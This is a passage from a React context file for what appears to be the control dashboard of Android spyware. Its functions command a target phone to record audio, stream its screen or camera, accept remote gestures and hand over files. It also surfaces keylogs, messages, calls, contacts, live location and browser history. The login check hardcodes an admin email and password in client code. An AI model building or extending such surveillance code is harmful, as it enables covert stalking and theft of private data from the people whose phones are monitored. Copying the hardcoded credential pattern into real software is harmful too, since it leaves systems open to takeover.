          setIsPreviewLoading(false)
          // Clean up status node so subsequent requests don't read stale state
          set(statusRef, null)
        }
      }
    })
    return () => unsubscribe()
  }, [isAuthenticated, activeDeviceId, isPreviewLoading])

  // Remote Database Operations
  const blockNumber = useCallback(async (number, type) => {
    if (!activeDeviceId) return
    const blockRef = doc(firestoreSync, 'devices', activeDeviceId, 'blocking', 'calls')
    const formattedDate = new Date().toISOString().split('T')[0]
    const newBlocked = {
      id: Math.random().toString(36).substring(7),
      number,
      type,
      date: formattedDate,
      blocked: true
    }
    const newList = [...blockedNumbers, newBlocked]
    const dataList = newList.map(item => ({
      id: item.id,
      number: item.number,
      type: item.type,
      date: item.date,
      blocked: item.blocked
    }))
    await setDoc(blockRef, { numbers: dataList })
    await set(ref(rtdbSync, `blocking/${activeDeviceId}/calls`), dataList)
  }, [activeDeviceId, blockedNumbers])

  const unblockNumber = useCallback(async (id) => {
    if (!activeDeviceId) return
    const blockRef = doc(firestoreSync, 'devices', activeDeviceId, 'blocking', 'calls')
    const newList = blockedNumbers.filter(b => b.id !== id)
    const dataList = newList.map(item => ({
      id: item.id,
      number: item.number,
      type: item.type,
      date: item.date,
      blocked: item.blocked
    }))
    await setDoc(blockRef, { numbers: dataList })
    await set(ref(rtdbSync, `blocking/${activeDeviceId}/calls`), dataList)
  }, [activeDeviceId, blockedNumbers])

  const deleteCall = useCallback(async (id) => {
    if (!activeDeviceId) return
    const callDoc = doc(firestoreSync, 'devices', activeDeviceId, 'calls', id)
    await deleteDoc(callDoc)
  }, [activeDeviceId])

  const forceSync = useCallback(async () => {
    if (!activeDeviceId) return
    const rtdbRef = ref(rtdbDefault, `commands/${activeDeviceId}`)
    await set(child(rtdbRef, 'forceSyncRequestedAt'), Date.now())
  }, [activeDeviceId])

  const toggleAssembleMode = useCallback(async (active) => {
    if (!activeDeviceId) return
    const assembleRef = ref(rtdbDefault, `commands/${activeDeviceId}/assembleMode`)
    await set(assembleRef, active)
  }, [activeDeviceId])

  const requestFileDownload = useCallback(async (filePath) => {
    if (!activeDeviceId) return
    setIsDownloadingFile(true)
    setFileDownloadError(null)
    setFileDownloadUrl(null)
    const explorerCmdRef = ref(rtdbMedia, `commands/${activeDeviceId}/fileExplorer`)
    await set(child(explorerCmdRef, 'downloadRequest'), filePath)
  }, [activeDeviceId])

  const requestFilePreview = useCallback(async (filePath) => {
    if (!activeDeviceId) return
    setIsPreviewLoading(true)
    setFilePreviewData(null)
    const explorerCmdRef = ref(rtdbMedia, `commands/${activeDeviceId}/fileExplorer`)
    await set(child(explorerCmdRef, 'previewRequest'), filePath)
  }, [activeDeviceId])

  const sendInstantCommand = useCallback(async (type, active, duration = null, camera = null) => {
    if (!activeDeviceId) return
    if (type === 'voice_record') {
      const voiceRecordRef = doc(firestoreMedia, 'devices', activeDeviceId, 'commands', 'voice_record_request')
      await setDoc(voiceRecordRef, {
        duration: duration !== null ? duration : 60,
        requestedAt: Date.now()
      })
      return
    }
    const rtdbRef = ref(rtdbDefault, `commands/${activeDeviceId}/instant/${type}`)
    const payload = {
      active,
      requestedAt: Date.now()
    }
    if (duration !== null) {
      payload.duration = duration
    }
    if (camera !== null) {
      payload.camera = camera
    }
    await set(rtdbRef, payload)
  }, [activeDeviceId])

  const setStreamState = useCallback(async (active, type = 'screen') => {
    if (!activeDeviceId) return
    // Optimistic local update — makes UI respond immediately without Firebase round-trip
    setIsStreamActive(active)
    setStreamType(active ? type : 'screen')
    const streamCmdRef = ref(rtdbWebRtc, `commands/${activeDeviceId}/stream`)
    if (active) {
      await set(streamCmdRef, {
        active: true,
        type,
        requestedAt: Date.now()
      })
    } else {
      await set(streamCmdRef, null)
      await set(ref(rtdbWebRtc, `live_stream/${activeDeviceId}`), null)
      await set(ref(rtdbWebRtc, `webrtc_signaling/${activeDeviceId}`), null)
      await set(ref(rtdbWebRtc, `commands/${activeDeviceId}/gestures`), null)
    }
  }, [activeDeviceId])

  const sendGesture = useCallback(async (gestureMap) => {
    if (!activeDeviceId) return
    const gesturesRef = ref(rtdbWebRtc, `commands/${activeDeviceId}/gestures`)
    const newGestureRef = push(gesturesRef)
    await set(newGestureRef, {
      ...gestureMap,
      timestamp: Date.now()
    })
  }, [activeDeviceId])

  const login = useCallback((username, password) => {
    if (username === 'admin@sampath.com' && password === 'Sampath@577') {
      setIsAuthenticated(true)
      return true
    }
    return false
  }, [])

  const logout = useCallback(() => {
    setIsAuthenticated(false)
    setHostingerToken('')
  }, [])

  const toggleAppBlock = useCallback(async (packageName) => {
    if (!activeDeviceId) return
    const blockRef = doc(firestoreSync, 'devices', activeDeviceId, 'blocking', 'apps')
    const newList = blockedApps.includes(packageName)
      ? blockedApps.filter(p => p !== packageName)
      : [...blockedApps, packageName]
    await setDoc(blockRef, { packages: newList })
  }, [activeDeviceId, blockedApps])

  const clearKeylogs = useCallback(async () => {
    if (!activeDeviceId) return
    await set(ref(rtdbSync, `keylogs/${activeDeviceId}`), null)
  }, [activeDeviceId])

  const mergedApps = useMemo(() => {
    return apps.map(app => ({
      ...app,
      isBlocked: blockedApps.includes(app.packageName)
    }))
  }, [apps, blockedApps])

  // Voice recordings: files uploaded explicitly by the "Record Audio" command from dashboard
  // These are stored in RTDB media with mime audio/* and have a hostingerFileId
  const voiceRecordings = useMemo(() => {
    return files.filter(f => {
      const mimeAudio = f.mime && f.mime.startsWith('audio/')
      const extAudio = f.ext && ['m4a', 'mp3', 'wav', 'ogg', 'aac', 'opus'].includes(f.ext.toLowerCase())
      const fromCommand = f.fromCommand === true || f.name?.startsWith('VoiceRecord_') // APK sets this when uploaded via dashboard command
      return (mimeAudio || extAudio) && fromCommand
    })
  }, [files])

  const value = useMemo(
    () => ({
      theme,
      setTheme,
      toggleTheme,
      sidebarCollapsed,
      setSidebarCollapsed,
      toggleSidebar,
      mobileNavOpen,
      setMobileNavOpen,
      commandPaletteOpen,
      setCommandPaletteOpen,
      
      isAuthenticated,
      login,
      logout,
      
      activeDeviceId,
      setActiveDeviceId,
      devices,
      hostingerToken,
      
      // Live sync data
      deviceStatus,
      liveLocation,
      calls,
      messages,
      instantMessages,
      blockedNumbers,
      apps: mergedApps,
      keylogs,
      browserHistory,
      alerts,
      pictures,
      files,
      contacts,
      commandResults,
      isStreamActive,
      streamType,
      activeCall,
      voiceRecordings,
      
      // Explorer operations & states
      isDownloadingFile,
      fileDownloadUrl,
      fileDownloadError,
      setFileDownloadUrl,
      setFileDownloadError,
      setIsDownloadingFile,
      requestFileDownload,
      isPreviewLoading,
      filePreviewData,
      setFilePreviewData,
      requestFilePreview,
      
      // Control ops
      blockNumber,
      unblockNumber,
      deleteCall,
      forceSync,
      toggleAssembleMode,
      toggleAppBlock,
      clearKeylogs,
      sendInstantCommand,
      setStreamState,
      sendGesture,
      
      toasts,
      addToast,
      removeToast,

      // Data Retention and Cleanup
      retentionSettings,
      cleanupLogs,
      isCleaningUp,
      cleanupStatus,
      fetchRetentionSettings,
      updateRetentionSettings,
      runDataCleanup,
    }),
    [
      theme,
      setTheme,
      toggleTheme,
      sidebarCollapsed,
      toggleSidebar,
      mobileNavOpen,
      setMobileNavOpen,
      commandPaletteOpen,
      setCommandPaletteOpen,
      
      isAuthenticated,
      login,
      logout,
      
      activeDeviceId,
      setActiveDeviceId,
      devices,
      hostingerToken,
      
      deviceStatus,
      liveLocation,
      calls,
      messages,
      instantMessages,
      blockedNumbers,
      mergedApps,
      keylogs,
      browserHistory,
      alerts,
      pictures,
      files,
      contacts,
      commandResults,
      isStreamActive,
      streamType,
      activeCall,
      voiceRecordings,
      
      isDownloadingFile,
      fileDownloadUrl,
      fileDownloadError,
      requestFileDownload,
      isPreviewLoading,
      filePreviewData,
      requestFilePreview,
      
      blockNumber,
      unblockNumber,
      deleteCall,
      forceSync,
      toggleAssembleMode,
      toggleAppBlock,
      clearKeylogs,
      sendInstantCommand,
      setStreamState,
      sendGesture,
      
      toasts,
      addToast,
      removeToast,

      // Data Retention and Cleanup
      retentionSettings,
      cleanupLogs,
      isCleaningUp,
      cleanupStatus,
      fetchRetentionSettings,
      updateRetentionSettings,
      runDataCleanup,
    ],
  )

  return <AppContext.Provider value={value}>{children}</AppContext.Provider>
}

export function useApp() {
  const ctx = useContext(AppContext)
  if (!ctx) throw new Error('useApp must be used within <AppProvider>')
  return ctx
}

export default AppContext
